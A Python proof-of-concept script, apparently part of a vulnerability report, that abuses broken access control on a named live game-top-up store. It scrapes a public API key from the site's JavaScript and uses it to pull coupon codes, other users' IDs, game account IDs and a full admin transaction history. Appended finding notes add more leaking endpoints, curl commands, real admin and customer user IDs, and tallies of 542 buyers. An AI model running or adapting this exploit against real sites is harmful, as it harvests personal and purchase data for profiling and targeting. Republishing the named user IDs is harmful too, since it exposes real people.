#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
hsagamestore.com 优惠券池 / 用户身份 / 全量成交流水 访问控制验证（只读）

用法:
    python3 poc.py                              # 默认 https://hsagamestore.com
    python3 poc.py --base https://other.example
    python3 poc.py --preview                    # 额外做一次券码验价（不核销）

判据（三条同时成立才算命中）:
    1) 从首页引用的 JS 里能取到 X-API-Key 静态常量（任何访客可读，不是会话凭据）
    2) 带该头、不带 Authorization / 不带 Cookie 请求 /api/my-coupons 返回 200 且 items 非空，
       items 里的 code 属于全站券池（接口名 my- 却返回非本人券）
    3) /api/coupon_usage 或 /api/coupon-stats 返回他人 user_id / 游戏 ID / 头像等身份字段
   负控: 不带 key 同端点应 403 Invalid Authorization；同 key 打 /api/admin/order-lookup 应 403 Admin only

注意: 全程只读。不要用取到的券码真实下单核销 —— 会消耗真实价值且产生状态变更。
"""
import argparse
import json
import re
import ssl
import sys
import time
import urllib.error
import urllib.request

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")


def _once(url, headers, method, body, timeout):
    req = urllib.request.Request(url, method=method, data=body)
    req.add_header("User-Agent", UA)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()          # 4xx/5xx 是结论的一部分，不重试
    except Exception as e:  # noqa: BLE001
        return -1, ("ERR " + repr(e)).encode()


def http(url, headers=None, method="GET", body=None, timeout=30, retries=3):
    """传输层失败（代理抖动 / 连接被掐）重试；拿到 HTTP 状态码就返回，不重试。"""
    last = (-1, b"")
    for i in range(retries):
        st, data = _once(url, headers, method, body, timeout)
        if st != -1:
            return st, data
        last = (st, data)
        if i + 1 < retries:
            time.sleep(2 * (i + 1))
    return last


def get_key(base):
    """从首页引用的 JS bundle 里现取 X-API-Key（不要抄死值，key 会轮换）"""
    st, body = http(base + "/")
    print(f"[*] GET {base}/ -> {st} ({len(body)} B)")
    js_urls = []
    if st == 200:
        html = body.decode("utf-8", "ignore")
        js_urls = re.findall(r"""(?:src|href)=["']([^"']+\.js[^"'?]*)["']""", html)
    # 该站常见形态: /simg/w2/web2.app.<hash>.js —— 首页没列出来就直接按模式猜
    js_urls += re.findall(r"/simg/[\w./-]*web2\.app\.[0-9a-f]+\.js", body.decode("utf-8", "ignore"))
    seen, keys = set(), []
    for u in js_urls:
        if u.startswith("//"):
            u = "https:" + u
        elif u.startswith("/"):
            u = base + u
        elif not u.startswith("http"):
            continue
        if u in seen:
            continue
        seen.add(u)
        s, js = http(u)
        if s != 200:
            continue
        txt = js.decode("utf-8", "ignore")
        for pat in (r"""API_KEY\s*[:=]\s*["']([^"']{16,})["']""",
                    r"""X-API-Key["']?\s*[:=]\s*["']([^"']{16,})["']""",
                    r"""["']([0-9a-f]{64})["']"""):
            keys += re.findall(pat, txt)
        if keys:
            print(f"[+] key 来源: {u}")
            break
    if not keys:
        return None
    key = keys[0]
    print(f"[+] X-API-Key (公开静态常量) = {key[:8]}...{key[-4:]}")
    return key


def _jexport(obj):
    return json.JSONEncoder(ensure_ascii=False).encode(obj)


def show(name, st, body, size=600):
    print(f"\n=== {name} ===  HTTP {st}  {len(body)} B")
    txt = body.decode("utf-8", "ignore")
    try:
        j = json.loads(txt)
        print(_jexport(j)[:size])
        return j
    except Exception:  # noqa: BLE001
        print(txt[:size])
        return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://hsagamestore.com")
    ap.add_argument("--preview", action="store_true", help="额外做一次券码验价（只验价不核销）")
    args = ap.parse_args()
    base = args.base.rstrip("/")

    key = get_key(base)
    if not key:
        print("[-] 未从 JS 中取到 key：bundle 改名/混淆时，改用全量 JS 搜 'X-API-Key'")
        return 2

    H = {"X-API-Key": key}
    HJSON = {"X-API-Key": key, "Content-Type": "application/json"}

    # ---------- 负控与基线 ----------
    s, b = http(base + "/api/my-coupons")
    print(f"\n[负控] GET /api/my-coupons 无 X-API-Key -> HTTP {s} {b[:160].decode('utf-8', 'ignore')}")
    s, b = http(base + "/api/this-path-does-not-exist-998877", headers=H)
    print(f"[基线] GET /api/<不存在路径> 带 key -> HTTP {s} {b[:160].decode('utf-8', 'ignore')}")
    # 同 key 打真 admin 端点应 403 "Admin only"：证明服务端有身份判定、只是这几个端点漏判
    for p in ("/api/admin/order-lookup", "/api/admin/orders/stuck", "/api/admin/live_prices"):
        s, b = http(base + p, headers=H)
        print(f"[对照] GET {p} 带 key -> HTTP {s} {b[:110].decode('utf-8', 'ignore')}")

    # ---------- 1. 全站券池 ----------
    s, b = http(base + "/api/my-coupons", headers=H)
    j = show("1) /api/my-coupons  (应只返回“我的券”，实测返回全站券池)", s, b)
    items = (j or {}).get("items") or []
    if items:
        print(f"[+] 券数 = {len(items)}；字段 = {sorted(items[0].keys())}")
        for it in items[:5]:
            c = str(it.get("code", ""))
            print("    code=%s*** sku=%s discount=%s left=%s"
                  % (c[:2], it.get("sku"), it.get("discount"), it.get("left")))

    # ---------- 2. 用券记录泄露用户身份 ----------
    s, b = http(base + "/api/coupon_usage", headers=H, timeout=120)  # 该端点可达 ~2MB，短超时会假否
    j = show("2) /api/coupon_usage  (泄露使用者 user_id / name / avatar)", s, b)
    us = (j or {}).get("usages") or []
    if us:
        print(f"[+] 用券记录 {len(us)} 条；字段 = {sorted(us[0].keys())}")
        for u in us[:3]:
            uid = str(u.get("user_id", ""))
            print("    user_id=***%s name=%s avatar=%s"
                  % (uid[-3:], u.get("name"), str(u.get("avatar"))[:24]))

    # ---------- 3. 券使用统计泄露游戏身份 ----------
    s, b = http(base + "/api/coupon-stats", headers=H)
    j = show("3) /api/coupon-stats  (泄露 target_id / ign / saved / src)", s, b)
    pp = (j or {}).get("people") or []
    if pp:
        print(f"[+] people {len(pp)} 条；字段 = {sorted(pp[0].keys())}")

    # ---------- 4. 后台成交流水 ----------
    s, b = http(base + "/api/admin/ticker_history", headers=H, timeout=60)
    j = show("4) /api/admin/ticker_history  (后台全量交易记录)", s, b, size=400)
    hist = (j or {}).get("history") or []
    if hist:
        print(f"[+] history 条数 = {len(hist)}；字段 = {sorted(hist[0].keys())}")
        st = {}
        for h in hist:
            st[h.get("status")] = st.get(h.get("status"), 0) + 1
        print(f"[+] status 分布 = {st}")

    # ---------- 5. 泄露券码可直接验价（可选，不核销） ----------
    if args.preview and items:
        code = items[0].get("code")
        sku = "x2-26793"
        payload = _jexport({"coupon_code": code, "sku": sku}).encode()
        s, b = http(base + "/api/app/coupon-preview", headers=HJSON, method="POST", body=payload)
        show(f"5) POST /api/app/coupon-preview  {{coupon_code:{str(code)[:2]}***, sku:{sku}}}", s, b)

    print("\n[结论] 若上述 1/2/4 均为 200 且无 Authorization/Cookie 也能取到全站券码与他人身份，"
          "则服务端缺失身份校验，仅靠前端公开静态 X-API-Key 做“门槛”，该门槛不构成鉴权。")
    return 0


if __name__ == "__main__":
    sys.exit(main())


# ============================================================================
# 【2026-11-09 合并补充 | finding_id=817】该 key 不是"券池专用"，而是 /api/* 全站
# 唯一准入判据。以下端点同样只需 X-API-Key 一个头、零登录零 Cookie 即可读取：
#
#   判据基线（缺头）：/api/coupon-feed、/api/fnt-keys、/api/gc/prices、/api/hot_deals、
#   /api/tabs、/api/search-popular 一律
#       403 {"detail":"Access Denied. Invalid Authorization."}
#   —— 说明该 header 是网关层唯一判据，不是可有可无的附加头。
#
#   带头后（均 200，实测字节数）：
#     /api/recent_orders            60276B  52 条真实成交
#        字段 buyer / uid / ign / sku / price / qty / src / coupon / coupon_save / pts_used / ts
#     /api/coupon-feed                     items[]: ign / target_id / zone_id / item_name / discount / ago
#        —— target_id + zone_id 即该玩家的游戏账号 ID 与区服 ID，是该站"按 playID+zoneID 代充"
#           业务模型下向他人账号充值的完整参数组合。
#     /api/public-profile/{uid}             success / uid / name / platform / orders / failed / spent / top_game
#                                    （消费能力画像：订单数、失败数、累计消费、主玩游戏）
#     /api/rank/alltime             60899B  rank[]: rank / uid / name / orders / spent / items
#     /api/gc/prices                134681B 全量礼品卡价格表 gid -> price
#     /api/telegram/gift-stock             {ok, stars:{total, items}, premium:{total,...}} 各档库存
#     /api/requests/catalog         538 条；/api/added-games 7921B；/api/daily-claims/public 439 条；
#     /api/vpn/claim_count          {total:2462, users:486}；/api/premium/stock；/api/sku_visibility
#     /api/admin/search-suggestions 200     后台商品/分类清单（个别 admin 端点漏校验）
#
#   同 key 打真 admin 端点仍被正确拦截（证明 key 不是管理员凭据，问题在业务面漏判）：
#     /api/admin/price_list -> "Not Admin"；/api/admin/game-src -> "Admin only"
#     /api/admin/x2/balance -> "Admin only"；/api/admin/sancay/search -> 403 "admin"
#     /api/reviews-admin/all -> "Admin only"；/api/social/history_admin -> "Not Admin"
#
#   边界（不夸大）：本轮未取得任何兑换码/兑换凭证 —— sn 字段只出现在订单跟踪的
#   已完成后端响应中，上述只读接口不返回。泄露的是用户标识、游戏账号参数、消费画像、
#   价格与库存，可支撑定向社工/错充验证/账号枚举，不直接等于发卡。
#
#   最小复现（三条 curl 即可定性）：
#     K='<现取>'
#     curl -s -o /dev/null -w '%{http_code}\n' "$BASE/api/coupon-feed"                    # 期望 403
#     curl -s -H "X-API-Key: $K" "$BASE/api/coupon-feed" | head -c 400                    # 期望 200
#     curl -s -H "X-API-Key: $K" "$BASE/api/public-profile/<uid>" | head -c 400            # 期望 200
# ============================================================================

# ============================================================================
# 【2026-11-10 合并补充 | finding_id=1220 / task#175】/api/admin/ticker_history 单端点量化取证
# （本条与上文 4) 同一端点、同一机理，故并入本条目而非新建；此处只补「量化强度」与「逐路由漏判」证据）
#
# 环境：2026-11-10 04:1xZ，本机 python3 requests 经平台记录代理，UA=$ARTEX_UA，间隔 >=1.8s；
#       全量 body 落盘 th_full.json（1,358,608 B）；流量绑定历史快照
#       1794256029-9743（同端点 200/1,355,102B）与 1794273748-4427（无 key 403 基线）。
#
# 全量核算（下载 body 后解析）：
#   records = 7117；distinct buyer_id = 542（真实 Telegram uid）
#   status: completed 3624 / success 3482 / SUCCESS 11
#   时间跨度：2026-01-21 02:28 PM -> 2026-11-10 09:44 AM（近 10 个月全量）
#   sum(price*qty) = 123,868,298 Ks
#   字段集 = {sku, item_name, price, status, time, buyer_name, buyer_id, game, qty}
#            （**不含** order_code / sn / slip / contact / player_id）
#   admin 自身 uid 5935660758 出现 446 条；多次采样 7115 -> 7116 -> 7117 递增 => 实时追加
#   前端消费者：app.js:20360 与 mini.js:11332 均位于 admin 看板的 ticker 段，
#              以 {X-API-Key + 可选 Authorization} 拉该路径 => 数据设计上只给后台看
#
# 逐路由漏判证据（同批同 Session，排除统一伪造 200）：
#   GET /api/admin/ticker_history 无 X-API-Key      -> 403 / 50B  {"detail":"Access Denied. Invalid Authorization."}
#   GET /api/zz-nope-54769c 带 key                  -> 404 / 22B  {"detail":"Not Found"}
#   GET /api/admin/deposits/pending 带 key          -> 403 / 23B  {"detail":"Admin only"}
#   GET /api/admin/orders-feed 带 key               -> 403 / 40B  {"success":false,"message":"Admin only"}
#   GET /api/admin/order-lookup?q=HSA 带 key        -> 403 / 40B  Admin only
#   OPTIONS /api/admin/ticker_history               -> 405 / 31B  Allow: GET（纯只读，无写面）
#   => 同一 key、同一时刻，同命名空间其它读口均被 admin 判权拦住，唯独该路由直出全量业务数据。
#
# 危害放大链：
#   ① 542 个真实 Telegram uid + 商品 + 金额 + 时间 => 离线消费画像、按高价值客户筛选
#      （admin 自身 446 条、最大客户 uid 254696136 357 条）；
#   ② buyer_id 可直接喂 GET /api/public-profile/{uid}（同 key，零凭据）把「流水」升级为「画像」；
#   ③ 不构成履约凭证泄露：7117 条中无 order_code / sn / slip（仅 3 条 item_name 含 "Code" 字样），
#      故不按「兑换凭证读取」定 critical。
#
# 证伪条件（均已实测否定）：
#   ① 无 key 也 200/1.36MB -> 不成立（实测 403/50B）；
#   ② history 只含调用者自身订单 -> 不成立（542 个不同 buyer_id、含 admin uid、跨 10 个月）；
#   ③ 200 是 WAF 伪造 -> 不成立（同刻随机路径 404/22B）；
#   ④ 该路由本是前台公开设计 -> 不成立（前端调用点位于 admin 看板模块，同命名空间其余全需 admin）。
# ============================================================================